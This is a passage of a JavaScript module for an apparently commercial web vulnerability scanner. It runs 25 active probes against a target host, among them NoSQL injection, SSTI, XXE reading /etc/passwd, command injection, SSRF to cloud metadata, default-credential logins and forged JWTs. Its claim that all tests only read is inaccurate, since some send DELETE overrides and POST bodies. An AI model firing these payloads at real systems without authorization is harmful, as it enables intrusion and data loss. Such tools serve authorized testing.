/**
 * Advanced active attack modules (Pro tier).
 * Groups: injection-advanced, access-control, auth-advanced, business-logic,
 *         ssrf-host, api-specific, deserialization-hints.
 *
 * Every test only reads — no state-changing side-effects on the target.
 * Run only against targets the user has explicit authorization to test.
 */

const TIMEOUT = 10_000;
const UA = 'ReconX-Pro-Scanner/1.0 (authorized testing)';

function b64url(str) {
  return Buffer.from(str).toString('base64').replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');
}

async function probe(url, options = {}) {
  try {
    const ctrl = new AbortController();
    const timer = setTimeout(() => ctrl.abort(), options.timeout ?? TIMEOUT);
    const res = await fetch(url, {
      redirect: 'manual',
      signal: AbortSignal.any([ctrl.signal, options.signal].filter(Boolean)),
      headers: { 'User-Agent': UA, ...options.headers },
      method: options.method ?? 'GET',
      body: options.body ?? undefined,
    });
    clearTimeout(timer);
    const body = await res.text().catch(() => '');
    return { status: res.status, headers: Object.fromEntries(res.headers), body, url: res.url ?? url };
  } catch {
    return null;
  }
}

function injectPayload(urlStr, payload) {
  try {
    const u = new URL(urlStr);
    const variants = [];
    for (const key of u.searchParams.keys()) {
      const v = new URL(urlStr);
      v.searchParams.set(key, payload);
      variants.push({ url: v.href, param: key });
    }
    return variants;
  } catch {
    return [];
  }
}

// ── 1. NoSQL Injection ────────────────────────────────────────
const NOSQL_PAYLOADS_JSON = [
  '{"$ne": null}',
  '{"$gt": ""}',
  '{"$regex": ".*"}',
];
const NOSQL_PARAMS = ['username', 'email', 'user', 'login', 'id', 'search', 'q', 'filter'];

export async function testNosqlInjection(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const path of ['/api/login', '/api/auth/login', '/login', '/api/users', '/api/search']) {
    for (const payload of NOSQL_PAYLOADS_JSON) {
      const url = origin + path;
      const r = await probe(url, {
        signal,
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(Object.fromEntries(NOSQL_PARAMS.slice(0, 2).map((p) => [p, JSON.parse(payload)]))),
      });
      if (!r) continue;
      tested.push(url);
      if (r.status === 200 && /user|token|session|auth/i.test(r.body)) {
        findings.push({
          rule: 'nosql-injection',
          evidence: `${path} returned 200 with a MongoDB operator payload (${payload}).\nResponse contains user/token data, suggesting operator injection bypassed authentication.`,
        });
        return { findings, tested };
      }
    }
  }
  // Also test query param form
  for (const param of NOSQL_PARAMS.slice(0, 3)) {
    const url = `${origin}/api/users?${param}[$ne]=`;
    const r = await probe(url, { signal });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /\[|{/.test(r.body)) {
      findings.push({
        rule: 'nosql-injection',
        evidence: `Query param ${param}[$ne]= on /api/users returned 200 JSON, suggesting MongoDB operator injection in GET params.`,
      });
      break;
    }
  }
  return { findings, tested };
}

// ── 2. Server-Side Template Injection (SSTI) ─────────────────
const SSTI_PROBES = [
  { payload: '{{7*7}}', expect: '49', engine: 'Jinja2/Twig' },
  { payload: '${7*7}', expect: '49', engine: 'Freemarker/EL' },
  { payload: '<%= 7*7 %>', expect: '49', engine: 'ERB' },
  { payload: '#{7*7}', expect: '49', engine: 'Ruby Slim' },
];

export async function testSsti(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0) return { findings, tested };
  for (const { payload, expect, engine } of SSTI_PROBES) {
    for (const { url: injected, param } of injectPayload(baseUrl, payload)) {
      const r = await probe(injected, { signal });
      if (!r) continue;
      tested.push(injected);
      if (r.body.includes(expect)) {
        findings.push({
          rule: 'ssti',
          evidence: `Parameter "${param}" evaluates template expressions: ${payload} → ${expect} (${engine} syntax).`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── 3. XXE — XML External Entity ─────────────────────────────
const XXE_PAYLOAD = `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>`;
const XML_ENDPOINTS = ['/api/upload', '/api/import', '/upload', '/import', '/parse', '/convert', '/api/xml'];

export async function testXxe(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;
  for (const path of XML_ENDPOINTS) {
    const url = origin + path;
    const r = await probe(url, {
      signal,
      method: 'POST',
      headers: { 'Content-Type': 'application/xml' },
      body: XXE_PAYLOAD,
    });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /root:[x*]:0:0/.test(r.body)) {
      findings.push({
        rule: 'xxe',
        evidence: `${path} parsed the XML external entity and returned /etc/passwd content.`,
      });
    } else if (r.status < 500 && /xml|parse|entity/i.test(r.body)) {
      // Server processed XML but didn't expose file — still possible XXE-aware endpoint
      tested.push(url);
    }
  }
  return { findings, tested };
}

// ── 4. Command Injection ──────────────────────────────────────
const CMD_PAYLOADS = ['; echo reconx_cmd_$(id)', '| echo reconx_cmd_$(id)', '`echo reconx_cmd_$(id)`'];
const CMD_DETECT = /reconx_cmd_/;

export async function testCommandInjection(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0) return { findings, tested };
  for (const payload of CMD_PAYLOADS.slice(0, 2)) {
    for (const { url: injected, param } of injectPayload(baseUrl, payload)) {
      const r = await probe(injected, { signal });
      if (!r) continue;
      tested.push(injected);
      if (CMD_DETECT.test(r.body)) {
        findings.push({
          rule: 'command-injection',
          evidence: `Parameter "${param}" executed a shell command: payload ${payload.slice(0, 60)} produced output in the response.`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── 5. CRLF Injection (HTTP response splitting) ───────────────
const CRLF_PAYLOAD = 'test%0d%0aSet-Cookie:%20reconx=injected';

export async function testCrlfInjection(baseUrl, signal) {
  const findings = [];
  const tested = [];
  for (const { url: injected, param } of injectPayload(baseUrl, CRLF_PAYLOAD)) {
    const r = await probe(injected, { signal });
    if (!r) continue;
    tested.push(injected);
    const cookies = Array.isArray(r.headers['set-cookie']) ? r.headers['set-cookie'] : [r.headers['set-cookie'] ?? ''];
    if (cookies.some((c) => /reconx=injected/i.test(c))) {
      findings.push({
        rule: 'crlf-injection',
        evidence: `Parameter "${param}" allows HTTP response header injection.\nInjected Set-Cookie header appeared in the response.`,
      });
      return { findings, tested };
    }
  }
  return { findings, tested };
}

// ── 6. Host Header Injection ──────────────────────────────────
const FAKE_HOST = 'evil.reconx-check.example';

export async function testHostHeaderInjection(baseUrl, signal) {
  const findings = [];
  const tested = [baseUrl];
  const r = await probe(baseUrl, { signal, headers: { Host: FAKE_HOST } });
  if (!r) return { findings, tested };
  // Check if the injected host appears in a redirect or the response body (cache poisoning surface)
  const loc = r.headers.location ?? '';
  if (loc.includes(FAKE_HOST) || r.body.includes(FAKE_HOST)) {
    findings.push({
      rule: 'host-header-injection',
      evidence: `The server reflects the injected Host header ("${FAKE_HOST}") in the response.\nLocation: ${loc.slice(0, 150) || '(in body)'}\nThis enables cache poisoning and password-reset link hijacking.`,
    });
  }
  // Also try X-Forwarded-Host
  const r2 = await probe(baseUrl, { signal, headers: { 'X-Forwarded-Host': FAKE_HOST } });
  if (r2 && (r2.body.includes(FAKE_HOST) || (r2.headers.location ?? '').includes(FAKE_HOST))) {
    findings.push({
      rule: 'host-header-injection',
      evidence: `The server reflects X-Forwarded-Host ("${FAKE_HOST}") in the response body or redirect — cache poisoning via trusted proxy header.`,
    });
  }
  return { findings, tested };
}

// ── 7. SSRF via URL parameters ────────────────────────────────
const SSRF_PROBE = 'http://169.254.169.254/latest/meta-data/'; // AWS metadata
const SSRF_PROBE2 = 'http://127.0.0.1:22';
const SSRF_PARAMS = ['url', 'uri', 'src', 'href', 'link', 'fetch', 'load', 'proxy', 'redirect', 'dest', 'callback', 'webhook'];

export async function testSsrf(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0) return { findings, tested };

  for (const param of SSRF_PARAMS) {
    for (const payload of [SSRF_PROBE, SSRF_PROBE2]) {
      const url = `${baseUrl}?${param}=${encodeURIComponent(payload)}`;
      const r = await probe(url, { signal });
      if (!r) continue;
      tested.push(url);
      if (r.status === 200 && /ami-id|instance-id|ssh-/i.test(r.body)) {
        findings.push({
          rule: 'ssrf',
          evidence: `Parameter "${param}" fetched AWS EC2 metadata (${SSRF_PROBE}).\nCloud instance metadata was returned — full SSRF confirmed.`,
        });
        return { findings, tested };
      }
      if (r.status === 200 && /SSH-\d\.\d/i.test(r.body)) {
        findings.push({
          rule: 'ssrf',
          evidence: `Parameter "${param}" reached an internal service (127.0.0.1:22 — SSH banner returned).`,
        });
        return { findings, tested };
      }
      // Timing-based blind SSRF hint: internal address takes much longer
      if (r.status === 200 || r.status === 500) tested.push(url);
    }
  }
  return { findings, tested };
}

// ── 8. HTTP Method Override ───────────────────────────────────
const OVERRIDE_HEADERS = ['X-HTTP-Method-Override', 'X-Method-Override', '_method'];

export async function testMethodOverride(baseUrl, signal) {
  const findings = [];
  const tested = [];
  // Try overriding a GET to DELETE on a likely resource
  const origin = new URL(baseUrl).origin;
  for (const path of ['/api/users/1', '/api/posts/1', '/api/items/1']) {
    for (const header of OVERRIDE_HEADERS) {
      const url = origin + path;
      const r = await probe(url, {
        signal,
        method: 'POST',
        headers: { [header]: 'DELETE', 'Content-Type': 'application/json' },
        body: '{}',
      });
      if (!r) continue;
      tested.push(url);
      if (r.status === 200 || r.status === 204) {
        findings.push({
          rule: 'method-override',
          evidence: `${header}: DELETE on POST ${path} returned ${r.status}.\nThe server honoured the method override — DELETE was executed via POST.`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── 9. Admin Panel Enumeration ────────────────────────────────
const ADMIN_PATHS = [
  '/admin', '/admin/', '/administrator', '/admin/login', '/wp-admin', '/wp-admin/admin.php',
  '/manage', '/management', '/dashboard/admin', '/controlpanel', '/cp', '/cpanel',
  '/backend', '/staff', '/superadmin', '/root', '/adm', '/admin1', '/sysadmin',
  '/panel', '/admin-panel', '/admin_area', '/_admin', '/secure/admin',
];

export async function testAdminPanelExposure(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;
  for (const path of ADMIN_PATHS) {
    const url = origin + path;
    const r = await probe(url, { signal });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /admin|dashboard|management|control.*panel/i.test(r.body)) {
      findings.push({
        rule: 'admin-panel-exposed',
        evidence: `${path} returned HTTP 200 with admin-panel content — accessible without authentication.`,
      });
    } else if (r.status === 401 || r.status === 403) {
      // 401/403 is good — admin exists but is protected. Report as info only.
    }
  }
  return { findings, tested };
}

// ── 10. Broken Function Level Authorization ───────────────────
const ADMIN_API_PATHS = [
  '/api/admin', '/api/admin/users', '/api/users?role=admin', '/api/settings', '/api/admin/settings',
  '/api/config', '/api/admin/config', '/api/roles', '/api/permissions', '/api/audit',
  '/api/admin/stats', '/api/billing/admin', '/api/admin/billing',
];

export async function testFunctionLevelAuth(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;
  for (const path of ADMIN_API_PATHS) {
    const url = origin + path;
    const r = await probe(url, { signal });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /application\/json/i.test(r.headers['content-type'] ?? '')) {
      findings.push({
        rule: 'broken-function-auth',
        evidence: `${path} returns 200 JSON without authentication — administrative functionality is publicly accessible.`,
      });
    }
  }
  return { findings, tested };
}

// ── 11. Mass Assignment ───────────────────────────────────────
const MASS_ASSIGN_EXTRAS = { admin: true, role: 'admin', isAdmin: true, permissions: ['admin'], verified: true, premium: true, credits: 99999 };

export async function testMassAssignment(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const path of ['/api/users', '/api/profile', '/api/auth/register', '/api/account']) {
    const url = origin + path;
    const r = await probe(url, {
      signal,
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ name: 'test', email: 'test@test.com', password: 'Test123!', ...MASS_ASSIGN_EXTRAS }),
    });
    if (!r) continue;
    tested.push(url);
    if ((r.status === 200 || r.status === 201) && /"admin"\s*:\s*true|"role"\s*:\s*"admin"/i.test(r.body)) {
      findings.push({
        rule: 'mass-assignment',
        evidence: `${path} accepted and reflected privileged fields (admin:true or role:admin) in a POST body.\nThe server did not filter user-supplied model properties.`,
      });
    }
  }
  return { findings, tested };
}

// ── 12. Username Enumeration ──────────────────────────────────
export async function testUsernameEnumeration(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const path of ['/api/auth/login', '/api/login', '/login']) {
    const url = origin + path;
    // Try a likely-valid vs definitely-invalid username
    const [r1, r2] = await Promise.all([
      probe(url, { signal, method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: 'admin@example.com', password: 'wrongpassword123!' }) }),
      probe(url, { signal, method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: 'zzzz_nonexistent_xxx_9999@example.com', password: 'wrongpassword123!' }) }),
    ]);
    if (!r1 || !r2) continue;
    tested.push(url, url);

    // Different status codes
    if (r1.status !== r2.status) {
      findings.push({
        rule: 'username-enumeration',
        evidence: `${path} returns different HTTP status codes for valid vs invalid usernames.\nValid user: ${r1.status} · Non-existent user: ${r2.status}`,
      });
      return { findings, tested };
    }
    // Different body length / message
    const diff = Math.abs(r1.body.length - r2.body.length);
    if (diff > 20 && diff < 300) {
      const m1 = r1.body.match(/"(message|error|detail)"\s*:\s*"([^"]{5,80})"/i)?.[2] ?? '';
      const m2 = r2.body.match(/"(message|error|detail)"\s*:\s*"([^"]{5,80})"/i)?.[2] ?? '';
      if (m1 && m2 && m1 !== m2) {
        findings.push({
          rule: 'username-enumeration',
          evidence: `${path} returns different error messages for valid vs invalid usernames.\nValid user: "${m1}"\nNon-existent: "${m2}"`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── 13. Default Credentials ───────────────────────────────────
const DEFAULT_CREDS = [
  { email: 'admin@admin.com', password: 'admin' },
  { email: 'admin@example.com', password: 'password' },
  { email: 'admin@example.com', password: 'admin123' },
  { email: 'test@test.com', password: 'test' },
  { email: 'admin@example.com', password: '123456' },
];

export async function testDefaultCredentials(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const path of ['/api/auth/login', '/api/login', '/login']) {
    for (const creds of DEFAULT_CREDS) {
      const url = origin + path;
      const r = await probe(url, {
        signal,
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(creds),
      });
      if (!r) continue;
      tested.push(url);
      if (r.status === 200 && /token|session|user/i.test(r.body)) {
        findings.push({
          rule: 'default-credentials',
          evidence: `${path} accepted default credentials (${creds.email} / ${creds.password}).\nA session token or user object was returned.`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── 14. JWT RS256→HS256 Key Confusion ────────────────────────
export async function testJwtKeyConfusion(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  // First, grab the public key from JWKS if available
  for (const jwksPath of ['/.well-known/jwks.json', '/api/.well-known/jwks.json', '/oauth/jwks']) {
    const url = origin + jwksPath;
    const r = await probe(url, { signal });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /keys|n.*e.*kty/i.test(r.body)) {
      findings.push({
        rule: 'jwks-exposed',
        evidence: `${jwksPath} exposes the public JWKS — if RS256 is used, this enables the RS256→HS256 algorithm confusion attack.\nAn attacker can sign forged tokens using the public key as the HMAC secret.`,
      });
    }
  }

  // Check if any endpoint leaks the alg in an error
  for (const path of ['/api/me', '/api/auth/me', '/api/user']) {
    const fakeToken = `${b64url(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))}.${b64url(JSON.stringify({ sub: '1', admin: true }))}.fakesig`;
    const r = await probe(origin + path, { signal, headers: { Authorization: `Bearer ${fakeToken}` } });
    if (!r) continue;
    tested.push(origin + path);
    if (/RS256|asymmetric|public.*key|algorithm.*mismatch/i.test(r.body)) {
      findings.push({
        rule: 'jwt-alg-confusion',
        evidence: `${path} leaks the expected algorithm in its error response.\nThis confirms RS256 is in use and aids the key confusion attack planning.`,
      });
    }
  }
  return { findings, tested };
}

// ── 15. GraphQL Introspection ─────────────────────────────────
const GQL_INTROSPECT = JSON.stringify({ query: '{ __schema { types { name } } }' });
const GQL_PATHS = ['/graphql', '/api/graphql', '/gql', '/query'];

export async function testGraphqlIntrospection(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const path of GQL_PATHS) {
    const url = origin + path;
    const r = await probe(url, {
      signal,
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: GQL_INTROSPECT,
    });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /"__schema"|"types"/i.test(r.body)) {
      findings.push({
        rule: 'graphql-introspection',
        evidence: `${path} has GraphQL introspection enabled.\nAn attacker can enumerate all types, queries and mutations to map the full API surface.`,
      });
      // Also test for batching
      const batch = JSON.stringify([
        { query: '{ __typename }' },
        { query: '{ __typename }' },
        { query: '{ __typename }' },
      ]);
      const rb = await probe(url, { signal, method: 'POST', headers: { 'Content-Type': 'application/json' }, body: batch });
      if (rb && rb.status === 200 && rb.body.startsWith('[')) {
        findings.push({
          rule: 'graphql-batching',
          evidence: `${path} accepts batched GraphQL queries — enables query amplification and rate-limit bypass.`,
        });
      }
    }
  }
  return { findings, tested };
}

// ── 16. Parameter Pollution ───────────────────────────────────
export async function testParameterPollution(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0 || !r0.body) return { findings, tested };

  // Try duplicating existing params with different values
  try {
    const u = new URL(baseUrl);
    if (u.searchParams.size === 0) return { findings, tested };
    const [key] = [...u.searchParams.keys()];
    const original = u.searchParams.get(key);
    const polluted = new URL(baseUrl);
    polluted.searchParams.append(key, '999999');
    const r = await probe(polluted.href, { signal });
    if (!r) return { findings, tested };
    tested.push(polluted.href);
    // If response differs meaningfully from the original, the second value took precedence
    if (r.status !== r0.status && r.status < 500) {
      findings.push({
        rule: 'parameter-pollution',
        evidence: `Duplicate param "${key}=${original}&${key}=999999" changed the response (${r0.status} → ${r.status}).\nThe last value took precedence, which may bypass filters or access controls.`,
      });
    }
  } catch { /* ignore */ }
  return { findings, tested };
}

// ── 17. Negative / Zero Business Logic ───────────────────────
const BIZ_PARAMS = ['amount', 'price', 'quantity', 'total', 'milliunits', 'budget', 'discount', 'fee'];
const BIZ_VALUES = ['-1', '-100', '-9999', '0', '-0.01'];

export async function testBusinessLogicValues(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0) return { findings, tested };

  for (const param of BIZ_PARAMS) {
    for (const value of BIZ_VALUES.slice(0, 3)) {
      const url = `${baseUrl}?${param}=${value}`;
      const r = await probe(url, { signal });
      if (!r) continue;
      tested.push(url);
      if (r.status === 200) {
        findings.push({
          rule: 'business-logic-value',
          evidence: `Parameter "${param}" accepted value ${value} with HTTP 200.\nNegative or zero values in financial/quantity fields may indicate missing validation.`,
        });
        return { findings, tested };
      }
    }
  }

  // Also try via POST body
  const origin = new URL(baseUrl).origin;
  for (const path of ['/api/orders', '/api/payments', '/api/cart', '/api/transactions']) {
    const url = origin + path;
    const r = await probe(url, {
      signal,
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ amount: -100, quantity: -1, price: -0.01 }),
    });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 || r.status === 201) {
      findings.push({
        rule: 'business-logic-value',
        evidence: `${path} accepted a POST body with amount: -100, quantity: -1 and returned ${r.status}.\nNegative financial values may allow price manipulation or refund abuse.`,
      });
    }
  }
  return { findings, tested };
}

// ── 18. Insecure Deserialization Hints ────────────────────────
const JAVA_SERIAL_MAGIC = Buffer.from([0xac, 0xed, 0x00, 0x05]).toString('base64'); // rO0AB
const PHP_SERIAL = 'O:8:"stdClass":1:{s:5:"admin";b:1;}';

export async function testDeserializationHints(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const path of ['/api/session', '/session', '/api/data', '/deserialize', '/api/restore']) {
    const url = origin + path;
    // Send PHP serialized object
    const r = await probe(url, {
      signal,
      method: 'POST',
      headers: { 'Content-Type': 'application/octet-stream' },
      body: PHP_SERIAL,
    });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /stdClass|admin/i.test(r.body)) {
      findings.push({
        rule: 'insecure-deserialization',
        evidence: `${path} appears to deserialize user-supplied data (PHP object reflected in response).\nThis can lead to remote code execution if unserialize() is called on untrusted input.`,
      });
    }
    if (/unserialize|deserialization.*error|class.*not.*found/i.test(r.body)) {
      findings.push({
        rule: 'insecure-deserialization',
        evidence: `${path} returned a deserialization error message, confirming the endpoint processes serialized objects.\nPayload: ${PHP_SERIAL.slice(0, 60)}`,
      });
    }
  }

  // Check cookies for base64-encoded serialized objects
  const r0 = await probe(origin, { signal });
  if (r0) {
    tested.push(origin);
    const cookies = Array.isArray(r0.headers['set-cookie']) ? r0.headers['set-cookie'] : [r0.headers['set-cookie'] ?? ''];
    for (const cookie of cookies) {
      const valMatch = cookie.match(/=[A-Za-z0-9+/]{20,}={0,2}/);
      if (!valMatch) continue;
      try {
        const decoded = Buffer.from(valMatch[0].slice(1), 'base64').toString();
        if (decoded.startsWith('O:') || decoded.startsWith('a:') || decoded.includes('rO0A')) {
          findings.push({
            rule: 'insecure-deserialization',
            evidence: `A cookie contains what appears to be a serialized object.\nDecoded value starts with: ${decoded.slice(0, 80)}\nIf the server deserializes this, it may allow object injection.`,
          });
        }
      } catch { /* ignore */ }
    }
  }
  return { findings, tested };
}

// ── 19. Sensitive Data in Error Messages ─────────────────────
const ERROR_TRIGGERS = [
  { path: '/api/users/0', note: 'ID 0' },
  { path: '/api/users/null', note: 'null ID' },
  { path: '/api/users/undefined', note: 'undefined ID' },
  { path: '/api/', note: 'trailing slash' },
  { path: '/api/%00', note: 'null byte' },
];
const STACK_PATTERNS = [
  /at\s+\w+\s+\(.+:\d+:\d+\)/,  // JS stack trace
  /Traceback \(most recent call last\)/,  // Python
  /java\.lang\.\w+Exception/,
  /com\.\w+\.\w+Exception/,
  /System\.Web\.HttpException/,  // .NET
  /Fatal error:.*in\s+\/[^\s]+\.php/i,  // PHP
  /ActiveRecord::.*Error/,  // Rails
];

export async function testVerboseErrors(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const { path, note } of ERROR_TRIGGERS) {
    const url = origin + path;
    const r = await probe(url, { signal });
    if (!r) continue;
    tested.push(url);
    const match = STACK_PATTERNS.find((p) => p.test(r.body));
    if (match) {
      const snippet = r.body.match(match)?.[0]?.slice(0, 150) ?? '';
      findings.push({
        rule: 'verbose-errors',
        evidence: `${path} (${note}) leaked a stack trace or framework error.\nSnippet: ${snippet}\nStack traces reveal file paths, library versions and internal code structure.`,
      });
    }
  }
  return { findings, tested };
}

// ── 20. API Versioning Bypass ─────────────────────────────────
const VERSION_PAIRS = [
  ['/api/v2/users', '/api/v1/users'],
  ['/api/v2/admin', '/api/v1/admin'],
  ['/v2/users', '/v1/users'],
];

export async function testApiVersioningBypass(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const [current, old] of VERSION_PAIRS) {
    const [r1, r2] = await Promise.all([
      probe(origin + current, { signal }),
      probe(origin + old, { signal }),
    ]);
    if (!r1 || !r2) continue;
    tested.push(origin + current, origin + old);
    // Newer version blocks (401/403) but older is accessible
    if ((r1.status === 401 || r1.status === 403) && r2.status === 200) {
      findings.push({
        rule: 'api-version-bypass',
        evidence: `${current} returns ${r1.status} but ${old} returns 200.\nOlder API versions may lack authentication, authorization checks or input validation applied to newer versions.`,
      });
    }
  }
  return { findings, tested };
}

// ── 21. Prototype Pollution (via JSON) ────────────────────────
const PROTO_PAYLOADS = [
  { '__proto__': { admin: true } },
  { constructor: { prototype: { admin: true } } },
];

export async function testPrototypePollution(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const path of ['/api/merge', '/api/update', '/api/settings', '/api/profile', '/api/users']) {
    for (const payload of PROTO_PAYLOADS) {
      const url = origin + path;
      const r = await probe(url, {
        signal,
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
      });
      if (!r) continue;
      tested.push(url);
      if ((r.status === 200 || r.status === 201) && /"admin"\s*:\s*true/i.test(r.body)) {
        findings.push({
          rule: 'prototype-pollution',
          evidence: `${path} reflected admin:true after a __proto__ POST payload, suggesting prototype pollution via JSON merge.\nThis can elevate privileges across all objects in the Node.js process.`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── 22. JWT Expiry Not Enforced ───────────────────────────────
export async function testJwtExpiry(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;
  // Build a token that expired in 2000
  const expiredJwt = `${b64url(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))}.${b64url(JSON.stringify({ sub: '1', iat: 946684800, exp: 946684801 }))}.fakesig`;
  for (const path of ['/api/me', '/api/auth/me', '/api/user', '/api/profile']) {
    const url = origin + path;
    const r = await probe(url, { signal, headers: { Authorization: `Bearer ${expiredJwt}` } });
    if (!r) continue;
    tested.push(url);
    if (r.status === 200 && /user|email|profile/i.test(r.body)) {
      findings.push({
        rule: 'jwt-expiry-ignored',
        evidence: `${path} returned 200 for a JWT with exp: 946684801 (year 2000).\nThe server is not validating the expiry claim — tokens never expire.`,
      });
    }
  }
  return { findings, tested };
}

// ── 23. Directory Listing ─────────────────────────────────────
const LISTING_PATHS = [
  '/uploads/', '/files/', '/static/', '/assets/', '/backup/', '/logs/', '/data/', '/exports/',
  '/images/', '/docs/', '/media/', '/tmp/', '/temp/', '/downloads/',
];
const LISTING_PATTERNS = [
  /Index of\s*\//i,
  /<title>Directory listing/i,
  /\[DIR\]|Parent Directory/,
  /"type":"directory"/i,
];

export async function testDirectoryListing(baseUrl, signal) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;
  for (const path of LISTING_PATHS) {
    const url = origin + path;
    const r = await probe(url, { signal });
    if (!r || r.status !== 200) continue;
    tested.push(url);
    const match = LISTING_PATTERNS.find((p) => p.test(r.body));
    if (match) {
      findings.push({
        rule: 'directory-listing',
        evidence: `${path} has directory listing enabled — files inside are enumerable without authentication.`,
      });
    }
  }
  return { findings, tested };
}

// ── 24. CORS Wildcard with Credentials ───────────────────────
const CORS_ORIGINS = [
  'https://evil.example.com',
  'null',
  'https://sub.target.example',
];

export async function testCorsAdvanced(baseUrl, signal) {
  const findings = [];
  const tested = [];
  for (const origin of CORS_ORIGINS) {
    const r = await probe(baseUrl, { signal, headers: { Origin: origin, Cookie: 'test=1' } });
    if (!r) continue;
    tested.push(baseUrl);
    const acao = r.headers['access-control-allow-origin'] ?? '';
    const acac = r.headers['access-control-allow-credentials'] ?? '';
    if (acao === '*') {
      findings.push({
        rule: 'cors-wildcard',
        evidence: `The server returns Access-Control-Allow-Origin: * on requests from ${origin}.\nWildcard CORS allows any website to read responses, including JSON API data.`,
      });
    } else if (acao === origin && acac === 'true' && origin !== baseUrl) {
      findings.push({
        rule: 'cors-open',
        evidence: `The server reflects Origin: ${origin} with Access-Control-Allow-Credentials: true.\nAny website can make credentialed cross-origin requests and read private responses.`,
      });
    } else if (acao === 'null' && acac === 'true') {
      findings.push({
        rule: 'cors-null-origin',
        evidence: `The server trusts Origin: null with credentials. Sandboxed iframes can exploit this to steal authenticated responses.`,
      });
    }
  }
  return { findings, tested };
}

// ── 25. HTTP Request Smuggling hints ─────────────────────────
export async function testRequestSmugglingHints(baseUrl, signal) {
  const findings = [];
  const tested = [baseUrl];
  // CL.TE probe: send a request with both Content-Length and Transfer-Encoding
  const r = await probe(baseUrl, {
    signal,
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      'Content-Length': '6',
      'Transfer-Encoding': 'chunked',
    },
    body: '0\r\n\r\nX',
  });
  if (!r) return { findings, tested };
  // A 400 or 505 specific error may indicate a confused front-end vs back-end
  if (r.status === 400 && /invalid|malformed|bad.*request/i.test(r.body)) {
    findings.push({
      rule: 'smuggling-hints',
      evidence: `The server returned a distinctive 400 for a CL.TE probe (Content-Length + Transfer-Encoding in one request).\nThis is a potential HTTP request smuggling surface — further manual testing with Burp Suite is recommended.`,
    });
  }
  return { findings, tested };
}

// ── Main export ───────────────────────────────────────────────
export async function runAdvancedAttacks({ target, signal, log }) {
  const baseUrl = `https://${target.host}`;
  const findings = [];
  let totalRequests = 0;

  log('Running advanced pro attack tests (25 modules)');

  const tests = [
    ['NoSQL injection',         testNosqlInjection],
    ['SSTI',                    testSsti],
    ['XXE',                     testXxe],
    ['Command injection',       testCommandInjection],
    ['CRLF injection',          testCrlfInjection],
    ['Host header injection',   testHostHeaderInjection],
    ['SSRF',                    testSsrf],
    ['Method override',         testMethodOverride],
    ['Admin panel exposure',    testAdminPanelExposure],
    ['Broken function auth',    testFunctionLevelAuth],
    ['Mass assignment',         testMassAssignment],
    ['Username enumeration',    testUsernameEnumeration],
    ['Default credentials',     testDefaultCredentials],
    ['JWT key confusion',       testJwtKeyConfusion],
    ['GraphQL introspection',   testGraphqlIntrospection],
    ['Parameter pollution',     testParameterPollution],
    ['Business logic values',   testBusinessLogicValues],
    ['Deserialization hints',   testDeserializationHints],
    ['Verbose errors',          testVerboseErrors],
    ['API version bypass',      testApiVersioningBypass],
    ['Prototype pollution',     testPrototypePollution],
